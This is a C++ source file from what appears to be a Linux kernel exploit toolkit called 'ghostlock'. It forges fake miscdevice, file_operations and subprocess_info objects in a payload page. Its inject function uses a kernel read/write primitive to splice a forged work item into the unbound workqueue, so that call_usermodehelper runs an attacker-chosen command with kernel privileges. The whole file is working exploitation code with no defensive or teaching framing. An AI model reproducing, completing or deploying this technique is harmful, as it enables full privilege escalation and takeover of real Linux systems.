#include "session/umh_stage.h"

#include <algorithm>
#include <cstring>

namespace ghostlock::session::umh {
    namespace {
        [[nodiscard]] bool put_bytes(std::span<std::byte> page, std::size_t offset,
                                     const void *data, std::size_t length) noexcept {
            if (offset > page.size() || length > page.size() - offset) {
                return false;
            }
            std::memcpy(page.data() + offset, data, length);
            return true;
        }

        [[nodiscard]] bool put64(std::span<std::byte> page, std::size_t offset,
                                 std::uint64_t value) noexcept {
            return put_bytes(page, offset, &value, sizeof(value));
        }

        [[nodiscard]] bool put32(std::span<std::byte> page, std::size_t offset,
                                 std::uint32_t value) noexcept {
            return put_bytes(page, offset, &value, sizeof(value));
        }

        [[nodiscard]] bool fits(std::span<std::byte> page, std::uint32_t offset,
                                std::size_t length) noexcept {
            return offset <= page.size() && length <= page.size() - offset;
        }

        [[nodiscard]] constexpr std::uint32_t pending_flag() noexcept {
            /* WORK_STRUCT_PENDING_BIT == 0 */
            return 1U;
        }

        [[nodiscard]] constexpr std::uint32_t pwq_flag() noexcept {
            /* WORK_STRUCT_PWQ_BIT == 2 */
            return 1U << 2;
        }

        [[nodiscard]] constexpr unsigned color_shift() noexcept {
            /* WORK_STRUCT_COLOR_SHIFT == 4; WORK_NR_COLORS is 16 on every
             * family this stage targets, so the nibble is the whole colour. */
            return 4U;
        }
    } // namespace

    bool forge_page(std::span<std::byte> page, std::uintptr_t payload_base,
                    const Layout &layout, const Symbols &symbols,
                    const PagePlan &plan, const Command &command,
                    Forged &out) noexcept {
        /* The miscdevice is read as a simple_attr by simple_attr_read/write:
         * the larger of the two views bounds the object. */
        const std::size_t misc_span = std::max<std::size_t>(
                static_cast<std::size_t>(layout.misc_mode) + sizeof(std::uint16_t),
                static_cast<std::size_t>(layout.sa_fmt) + sizeof(std::uint64_t));
        const std::size_t completion_span =
                static_cast<std::size_t>(layout.comp_task_list) + 2U * sizeof(std::uint64_t);

        std::size_t strings_needed = command.path.size() + 1U;
        for (const std::string_view argument : command.argv) {
            strings_needed += argument.size() + 1U;
        }
        for (const std::string_view entry : command.envp) {
            strings_needed += entry.size() + 1U;
        }
        const std::size_t argv_span = (command.argv.size() + 1U) * sizeof(std::uint64_t);
        const std::size_t envp_span = (command.envp.size() + 1U) * sizeof(std::uint64_t);

        if (!fits(page, plan.controller, misc_span) ||
            !fits(page, plan.data, misc_span) ||
            !fits(page, plan.fops, layout.fops_size) ||
            !fits(page, plan.fmt, 6U) ||
            !fits(page, plan.sub, layout.sub_size) ||
            !fits(page, plan.completion, completion_span) ||
            !fits(page, plan.argv, argv_span) ||
            !fits(page, plan.envp, envp_span) ||
            !fits(page, plan.strings, plan.strings_capacity) ||
            strings_needed > plan.strings_capacity) {
            return false;
        }

        /* Every object this function writes must be disjoint. The caller owns
         * the plan, but an overlapping plan would silently corrupt the carrier
         * (for example, a page layout that lets fops run into the fmt string). */
        struct ObjectSpan final {
            std::uint64_t begin;
            std::uint64_t end;
        };
        const ObjectSpan objects[] = {
                {plan.controller, plan.controller + misc_span},
                {plan.data, plan.data + misc_span},
                {plan.fops, plan.fops + layout.fops_size},
                {plan.fmt, plan.fmt + 6U},
                {plan.completion, plan.completion + completion_span},
                {plan.sub, plan.sub + layout.sub_size},
                {plan.argv, plan.argv + argv_span},
                {plan.envp, plan.envp + envp_span},
                {plan.strings, plan.strings + strings_needed},
        };
        for (std::size_t i = 0; i < std::size(objects); ++i) {
            for (std::size_t j = i + 1U; j < std::size(objects); ++j) {
                if (objects[i].begin < objects[j].end && objects[j].begin < objects[i].end) {
                    return false;
                }
            }
        }

        const auto va = [payload_base](std::uint32_t offset) noexcept {
            return payload_base + static_cast<std::uintptr_t>(offset);
        };
        const std::uintptr_t controller = va(plan.controller);
        const std::uintptr_t data = va(plan.data);
        const std::uintptr_t fops = va(plan.fops);
        const std::uintptr_t fmt = va(plan.fmt);
        const std::uintptr_t sub = va(plan.sub);
        const std::uintptr_t completion = va(plan.completion);
        const std::uintptr_t controller_list =
                controller + static_cast<std::uintptr_t>(layout.misc_list);
        const std::uintptr_t data_list = data + static_cast<std::uintptr_t>(layout.misc_list);

        /* Controller C: minor 223 while probing, name/set = debugfs_u64_set,
         * fops = our table, list.next = D's list node (the W1 write puts C at
         * misc_list.next; D then follows C and the real uinput follows D),
         * data = &C.minor (write "0" to C to drop its minor to 0),
         * fmt = the "%llu\n" in this same page. */
        if (!put32(page, plan.controller + layout.misc_minor, symbols.uinput_minor) ||
            !put64(page, plan.controller + layout.misc_name, symbols.debugfs_u64_set) ||
            !put64(page, plan.controller + layout.misc_fops, fops) ||
            !put64(page, plan.controller + layout.misc_list, data_list) ||
            !put64(page, plan.controller + layout.sa_data,
                   controller + layout.misc_minor) ||
            !put64(page, plan.controller + layout.sa_fmt, fmt)) {
            return false;
        }

        /* Data D: same minor/fops; list.next = the real uinput's list node so
         * the kernel's list stays walkable after C; data = &C.data (C's write
         * then retargets D, D's write performs the actual store). */
        if (!put32(page, plan.data + layout.misc_minor, symbols.uinput_minor) ||
            !put64(page, plan.data + layout.misc_name, symbols.debugfs_u64_set) ||
            !put64(page, plan.data + layout.misc_fops, fops) ||
            !put64(page, plan.data + layout.misc_list,
                   symbols.uinput_misc + layout.misc_list) ||
            !put64(page, plan.data + layout.sa_data,
                   controller + layout.sa_data) ||
            !put64(page, plan.data + layout.sa_fmt, fmt)) {
            return false;
        }

        if (!put64(page, plan.fops + layout.fops_owner, 0) ||
            !put64(page, plan.fops + layout.fops_llseek, symbols.default_llseek) ||
            !put64(page, plan.fops + layout.fops_read, symbols.simple_attr_read) ||
            !put64(page, plan.fops + layout.fops_write, symbols.simple_attr_write)) {
            return false;
        }

        static constexpr char kFormat[] = "%llu\n";
        if (!put_bytes(page, plan.fmt, kFormat, sizeof(kFormat))) {
            return false;
        }

        /* completion: done = 0, wait.task_list self-linked. complete() only
         * touches this object; it must exist because umh_complete() frees the
         * subprocess_info when complete == NULL. */
        const std::uintptr_t task_list =
                completion + static_cast<std::uintptr_t>(layout.comp_task_list);
        if (!put32(page, plan.completion + layout.comp_done, 0) ||
            !put64(page, plan.completion + layout.comp_task_list, task_list) ||
            !put64(page, plan.completion + layout.comp_task_list + 8U, task_list)) {
            return false;
        }

        /* subprocess_info skeleton. work.func is rewritten by inject() with the
         * live symbol; the data/entry words stay zero until then. */
        if (!put64(page, plan.sub + layout.sub_complete, completion) ||
            !put64(page, plan.sub + layout.sub_path, va(plan.strings)) ||
            !put64(page, plan.sub + layout.sub_argv, va(plan.argv)) ||
            !put64(page, plan.sub + layout.sub_envp, va(plan.envp)) ||
            !put32(page, plan.sub + layout.sub_wait, 0)) {
            return false;
        }

        /* Strings: path first, then each argv entry, then each envp entry. The
         * path pointer always points at the path string; argv[0] is whatever the
         * caller supplied (normally the same string). */
        std::size_t cursor = plan.strings;
        const auto copy_string = [&](std::string_view text) noexcept -> std::uintptr_t {
            const std::uintptr_t address = va(static_cast<std::uint32_t>(cursor));
            std::memcpy(page.data() + cursor, text.data(), text.size());
            page[cursor + text.size()] = std::byte{0};
            cursor += text.size() + 1U;
            return address;
        };

        const std::uintptr_t path_address = copy_string(command.path);
        std::size_t argv_index = 0;
        for (const std::string_view argument : command.argv) {
            const std::uintptr_t address = copy_string(argument);
            if (!put64(page, plan.argv + argv_index * sizeof(std::uint64_t), address)) {
                return false;
            }
            ++argv_index;
        }
        if (!put64(page, plan.argv + argv_index * sizeof(std::uint64_t), 0)) {
            return false;
        }
        std::size_t envp_index = 0;
        for (const std::string_view entry : command.envp) {
            const std::uintptr_t address = copy_string(entry);
            if (!put64(page, plan.envp + envp_index * sizeof(std::uint64_t), address)) {
                return false;
            }
            ++envp_index;
        }
        if (!put64(page, plan.envp + envp_index * sizeof(std::uint64_t), 0)) {
            return false;
        }

        out = Forged{
                .controller = controller,
                .data = data,
                .controller_list = controller_list,
                .data_list = data_list,
                .fops = fops,
                .fmt = fmt,
                .sub = sub,
                .path = path_address,
                .argv = va(plan.argv),
                .envp = va(plan.envp),
                .completion = completion,
        };
        return true;
    }

    bool Io::read32(std::uintptr_t address, std::uint32_t &value) {
        std::uint64_t word = 0;
        const std::uintptr_t aligned = address & ~static_cast<std::uintptr_t>(7U);
        if (!read64(aligned, word)) {
            return false;
        }
        const unsigned shift = static_cast<unsigned>((address & 7U) * 8U);
        value = static_cast<std::uint32_t>(word >> shift);
        return true;
    }

    bool Io::write32(std::uintptr_t address, std::uint32_t value) {
        std::uint64_t word = 0;
        const std::uintptr_t aligned = address & ~static_cast<std::uintptr_t>(7U);
        if (!read64(aligned, word)) {
            return false;
        }
        const unsigned shift = static_cast<unsigned>((address & 7U) * 8U);
        const std::uint64_t mask = static_cast<std::uint64_t>(0xffffffffULL) << shift;
        word = (word & ~mask) | (static_cast<std::uint64_t>(value) << shift);
        return write64(aligned, word);
    }

    bool Io::write_bytes(std::uintptr_t address, std::span<const std::byte> data) {
        std::size_t done = 0;
        while (done < data.size()) {
            const std::size_t misalign =
                    static_cast<std::size_t>((address + done) & static_cast<std::uintptr_t>(7U));
            const std::size_t chunk =
                    std::min<std::size_t>(8U - misalign, data.size() - done);
            if (chunk == 8U) {
                std::uint64_t word = 0;
                std::memcpy(&word, data.data() + done, sizeof(word));
                if (!write64(address + done, word)) {
                    return false;
                }
            } else {
                const std::uintptr_t word_address =
                        (address + done) & ~static_cast<std::uintptr_t>(7U);
                std::uint64_t word = 0;
                if (!read64(word_address, word)) {
                    return false;
                }
                const unsigned shift = static_cast<unsigned>(((address + done) & 7U) * 8U);
                for (std::size_t i = 0; i < chunk; ++i) {
                    const unsigned shift_i = shift + static_cast<unsigned>(i * 8U);
                    word &= ~(static_cast<std::uint64_t>(0xffU) << shift_i);
                    word |= static_cast<std::uint64_t>(std::to_integer<unsigned>(data[done + i]))
                            << shift_i;
                }
                if (!write64(word_address, word)) {
                    return false;
                }
            }
            done += chunk;
        }
        return true;
    }

    InjectResult inject(Io &io, const Layout &layout, const Symbols &symbols,
                        const Forged &forged,
                        const std::function<bool()> &wake) noexcept {
        InjectResult result{};
        std::uint64_t wq = 0;
        std::uint64_t pwq = 0;
        std::uint64_t pool = 0;
        std::uint64_t pwq_wq = 0;
        if (!io.read64(symbols.system_unbound_wq, wq) || wq == 0 ||
            !io.read64(wq + layout.wq_dfl_pwq, pwq) || pwq == 0 ||
            !io.read64(pwq + layout.pwq_pool, pool) || pool == 0 ||
            !io.read64(pwq + layout.pwq_wq, pwq_wq)) {
            result.status = InjectStatus::IoError;
            return result;
        }
        if (pwq_wq != wq) {
            result.status = InjectStatus::BadTopology;
            return result;
        }

        std::uint32_t refcnt = 0;
        std::uint32_t color = 0;
        std::uint32_t nr_active = 0;
        std::uint32_t max_active = 0;
        if (!io.read32(pwq + layout.pwq_refcnt, refcnt) ||
            !io.read32(pwq + layout.pwq_work_color, color) ||
            !io.read32(pwq + layout.pwq_nr_active, nr_active) ||
            !io.read32(pwq + layout.pwq_max_active, max_active)) {
            result.status = InjectStatus::IoError;
            return result;
        }
        if (refcnt == 0 || max_active == 0 || nr_active >= max_active) {
            result.status = InjectStatus::PoolBusy;
            return result;
        }

        const std::uintptr_t worklist = pool + layout.pool_worklist;
        std::uint64_t next = 0;
        std::uint64_t prev = 0;
        if (!io.read64(worklist, next) || !io.read64(worklist + 8U, prev)) {
            result.status = InjectStatus::IoError;
            return result;
        }
        if (next != worklist || prev != worklist) {
            result.status = InjectStatus::PoolBusy;
            return result;
        }

        const std::uint32_t work_color = color & 0x0fU;
        const std::uintptr_t entry = forged.sub + layout.work_entry;
        const std::uint64_t work_data =
                static_cast<std::uint64_t>(pwq) | pending_flag() | pwq_flag() |
                (static_cast<std::uint64_t>(work_color) << color_shift());

        if (!io.write64(forged.sub + layout.work_data, work_data) ||
            !io.write64(forged.sub + layout.work_entry, worklist) ||
            !io.write64(forged.sub + layout.work_entry + 8U, prev) ||
            !io.write64(forged.sub + layout.work_func,
                        symbols.call_usermodehelper_exec_work) ||
            !io.write64(forged.sub + layout.sub_complete, forged.completion) ||
            !io.write32(forged.sub + layout.sub_wait, 0)) {
            result.status = InjectStatus::IoError;
            return result;
        }

        const std::uintptr_t in_flight =
                pwq + layout.pwq_nr_in_flight + static_cast<std::uintptr_t>(work_color) * 4U;
        std::uint32_t in_flight_count = 0;
        if (!io.read32(in_flight, in_flight_count) ||
            !io.write32(in_flight, in_flight_count + 1U) ||
            !io.write32(pwq + layout.pwq_nr_active, nr_active + 1U) ||
            !io.write32(pwq + layout.pwq_refcnt, refcnt + 1U)) {
            result.status = InjectStatus::IoError;
            return result;
        }

        /* insert_work()'s list_add_tail. The new node is fully initialised
         * before either head link moves, so a worker that picks it up sees a
         * complete work. */
        if (!io.write64(prev, entry) || !io.write64(worklist + 8U, entry)) {
            result.status = InjectStatus::IoError;
            return result;
        }

        result.status = InjectStatus::Ok;
        result.work = forged.sub;
        result.woke = wake ? wake() : false;
        return result;
    }
} // namespace ghostlock::session::umh
